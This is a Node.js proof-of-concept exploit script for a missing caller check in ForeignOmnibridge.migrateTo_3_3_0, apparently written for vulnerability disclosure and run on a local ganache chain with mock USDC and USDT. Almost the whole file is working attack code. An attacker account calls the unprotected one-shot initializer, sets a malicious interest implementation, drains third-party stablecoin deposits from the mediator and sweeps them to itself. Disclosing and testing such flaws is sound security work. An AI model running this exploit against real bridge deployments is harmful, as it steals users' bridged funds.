// PoC 2: ForeignOmnibridge.migrateTo_3_3_0(address,address) has no caller check.
//
//   node poc2.js
//
// Missing check: HomeOmnibridge.migrateTo_3_3_0 has `require(msg.sender == address(this))` next to the
// one-shot flag; ForeignOmnibridge.migrateTo_3_3_0 has only the flag. On any mediator whose one-shot
// flag is not set yet, any EOA can (a) replace the token factory, (b) point the "interest
// implementation" of USDC and USDT at an arbitrary contract they control and (c) make the mediator
// transfer minCash-exceeding balances of USDC/USDT to it.
const ganache = require('ganache');
const Web3 = require('web3');
const path = require('path');

const TAG = process.argv[2] || 'current';
const arts = require(path.join(__dirname, `artifacts-${TAG}.json`));
const USDC = '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48'; // hardcoded in migrateTo_3_3_0
const USDT = '0xdAC17F958D2ee523a2206206994597C13D831ec7'; // hardcoded in migrateTo_3_3_0

const provider = ganache.provider({
  logging: { quiet: true },
  wallet: { totalAccounts: 10, defaultBalance: 100000 },
  miner: { blockGasLimit: 30000000 },
  chain: { hardfork: 'istanbul', allowUnlimitedContractSize: true, allowUnlimitedContractSizeForDeployment: true },
});
const web3 = new Web3(provider);
const E = (n) => web3.utils.toWei(String(n), 'ether');
const U = (n) => String(Math.round(n * 1e6)); // USDC 6 decimals
const W = (v) => web3.utils.fromWei(String(v), 'ether');

let accounts;
async function deploy(name, args = [], opts = {}) {
  const a = arts[name];
  const c = new web3.eth.Contract(a.abi);
  const inst = await c
    .deploy({ data: a.bytecode, arguments: args })
    .send({ from: opts.from || accounts[0], gas: 12000000, value: opts.value || 0 });
  return new web3.eth.Contract(a.abi, inst.options.address);
}

async function main() {
  accounts = await web3.eth.getAccounts();
  const [owner, user, , attacker, , homeMediator] = accounts;

  const amb = await deploy('MockAMB', [4000000]);

  // deploy the USDC mock once, then move its runtime code to the canonical USDC address that
  // migrateTo_3_3_0 hardcodes (equivalent to forking mainnet, without an RPC)
  const usdcTemplate = await deploy('MockUSDC');
  const code = await web3.eth.getCode(usdcTemplate.options.address);
  await new Promise((res, rej) =>
    provider.send({ jsonrpc: '2.0', id: 1, method: 'evm_setAccountCode', params: [USDC, code] }, (e, r) =>
      e ? rej(e) : r.error ? rej(new Error(r.error.message)) : res(r.result)
    )
  );
  await new Promise((res, rej) =>
    provider.send({ jsonrpc: '2.0', id: 2, method: 'evm_setAccountCode', params: [USDT, code] }, (e, r) =>
      e ? rej(e) : r.error ? rej(new Error(r.error.message)) : res(r.result)
    )
  );
  const usdc = new web3.eth.Contract(arts.MockUSDC.abi, USDC);
  const usdt = new web3.eth.Contract(arts.MockUSDC.abi, USDT);
  console.log(`USDC mock installed at ${USDC} (decimals=${await usdc.methods.decimals().call()})`);
  console.log(`USDT mock installed at ${USDT} (decimals=${await usdt.methods.decimals().call()})`);

  // ---- production-shaped foreign mediator ----
  const impl = await deploy('ForeignOmnibridge', [' from xDai']);
  const proxy = await deploy('EternalStorageProxy');
  await proxy.methods.upgradeTo(6, impl.options.address).send({ from: owner });
  const factory = await deploy('TokenFactory', [owner, usdcTemplate.options.address]);
  const mediator = new web3.eth.Contract(arts.ForeignOmnibridge.abi, proxy.options.address);
  await mediator.methods
    .initialize(
      amb.options.address,
      homeMediator,
      [E(1e10), E(1e9), '1'], // dailyLimit, maxPerTx (defaults, 18-decimal scale)
      [E(1e10), E(1e9)],
      500000, // requestGasLimit before the 3.3.0 migration
      owner,
      factory.options.address
    )
    .send({ from: owner, gas: 3000000 });

  // ---- third-party USDC sitting in the mediator (ordinary users bridging USDC to Gnosis) ----
  await usdc.methods.mint(user, U(10000000)).send({ from: owner, gas: 200000 });
  await usdc.methods.approve(proxy.options.address, U(10000000)).send({ from: user });
  await mediator.methods['relayTokens(address,address,uint256)'](USDC, user, U(10000000)).send({ from: user, gas: 1000000 });

  // migrateTo_3_3_0 also requires mediatorBalance(USDT) > 750'000, so USDT has to sit in the
  // mediator as well (it did at the time of the real 3.3.0 upgrade).
  await usdt.methods.mint(user, U(3000000)).send({ from: owner, gas: 200000 });
  await usdt.methods.approve(proxy.options.address, U(3000000)).send({ from: user });
  await mediator.methods['relayTokens(address,address,uint256)'](USDT, user, U(3000000)).send({ from: user, gas: 1000000 });

  console.log(`mediatorBalance(USDC) = ${Number(await mediator.methods.mediatorBalance(USDC).call()) / 1e6} USDC`);
  console.log(`mediator USDC balance = ${Number(await usdc.methods.balanceOf(proxy.options.address).call()) / 1e6} USDC`);
  console.log(`mediatorBalance(USDT) = ${Number(await mediator.methods.mediatorBalance(USDT).call()) / 1e6} USDT`);
  console.log(`mediator USDT balance = ${Number(await usdt.methods.balanceOf(proxy.options.address).call()) / 1e6} USDT`);
  console.log(`requestGasLimit       = ${await mediator.methods.requestGasLimit().call()}`);

  // ---- attacker: arbitrary interest implementation that answers isInterestSupported() == true ----
  const evil = await deploy('MaliciousInterestImpl', [attacker], { from: attacker });
  console.log(`\nattacker EOA ${attacker}`);
  console.log(`attacker contract ${evil.options.address}`);

  const before = await usdc.methods.balanceOf(evil.options.address).call();
  try {
    await mediator.methods.migrateTo_3_3_0(factory.options.address, evil.options.address).call({ from: attacker });
    console.log('  dry-run call: ok');
  } catch (e) {
    console.log('  dry-run call reverted: ' + e.message.split('\n')[0]);
  }
  console.log(`\ncalling migrateTo_3_3_0(factory=${factory.options.address}, interestImpl=${evil.options.address}) from the attacker EOA...`);
  const rc = await mediator.methods
    .migrateTo_3_3_0(factory.options.address, evil.options.address)
    .send({ from: attacker, gas: 3000000 });
  console.log(`  tx succeeded (status ${rc.status}), gas used ${rc.gasUsed}`);

  const after = await usdc.methods.balanceOf(evil.options.address).call();
  console.log(`  USDC moved to the attacker's contract: ${Number(after) / 1e6} USDC (was ${Number(before) / 1e6})`);
  console.log(`  mediator USDC balance now           : ${Number(await usdc.methods.balanceOf(proxy.options.address).call()) / 1e6} USDC`);
  console.log(`  USDT moved to the attacker's contract: ${Number(await usdt.methods.balanceOf(evil.options.address).call()) / 1e6} USDT`);
  console.log(`  mediator USDT balance now           : ${Number(await usdt.methods.balanceOf(proxy.options.address).call()) / 1e6} USDT`);
  console.log(`  mediatorBalance(USDC) accounting     : ${Number(await mediator.methods.mediatorBalance(USDC).call()) / 1e6} USDC (unchanged)`);
  console.log(`  requestGasLimit now                  : ${await mediator.methods.requestGasLimit().call()} (set by the attacker)`);
  console.log(`  tokenFactory now                     : ${await mediator.methods.tokenFactory().call()}`);
  console.log(`  interestImplementation(USDC) now     : ${await mediator.methods.interestImplementation(USDC).call()}`);

  // attacker cashes out
  await evil.methods.sweep(USDC).send({ from: attacker, gas: 200000 });
  await evil.methods.sweep(USDT).send({ from: attacker, gas: 200000 });
  console.log(`\n  attacker EOA USDC after sweep        : ${Number(await usdc.methods.balanceOf(attacker).call()) / 1e6} USDC`);
  console.log(`  attacker EOA USDT after sweep        : ${Number(await usdt.methods.balanceOf(attacker).call()) / 1e6} USDT`);

  // a second call is blocked by the one-shot flag
  let second = 'succeeded';
  try {
    await mediator.methods.migrateTo_3_3_0(factory.options.address, evil.options.address).send({ from: attacker, gas: 3000000 });
  } catch (e) {
    second = 'reverted (one-shot flag already set)';
  }
  console.log(`  second migrateTo_3_3_0 call          : ${second}`);

  // ---- contrast: the Home-side twin has the caller check ----
  const homeImpl = await deploy('HomeOmnibridge', [' from Mainnet']);
  const homeProxy = await deploy('EternalStorageProxy');
  await homeProxy.methods.upgradeTo(8, homeImpl.options.address).send({ from: owner });
  const home = new web3.eth.Contract(arts.HomeOmnibridge.abi, homeProxy.options.address);
  await home.methods
    .initialize(
      amb.options.address,
      homeMediator,
      [E(1e10), E(1e9), '1'],
      [E(1e10), E(1e9)],
      '0x0000000000000000000000000000000000000000', // gas limit manager (optional)
      owner,
      factory.options.address,
      '0x0000000000000000000000000000000000000000', // fee manager (optional)
      '0x0000000000000000000000000000000000000000' // forwarding rules manager (optional)
    )
    .send({ from: owner, gas: 3000000 });
  let homeCall;
  try {
    await home.methods
      .migrateTo_3_3_0(factory.options.address, factory.options.address, factory.options.address, factory.options.address)
      .call({ from: attacker });
    homeCall = 'accepted (same bug on the home side)';
  } catch (e) {
    homeCall = 'reverted: HomeOmnibridge.migrateTo_3_3_0 requires msg.sender == address(this)';
  }
  console.log(`\n  contrast, HomeOmnibridge.migrateTo_3_3_0 called by the same EOA: ${homeCall}`);

  console.log(`\nRESULT: ${after !== '0' ? 'VULNERABLE (unprotected one-shot initializer let an EOA move third-party USDC)' : 'not exploitable'}`);
}

main().then(() => process.exit(0)).catch((e) => {
  console.error(e);
  process.exit(1);
});
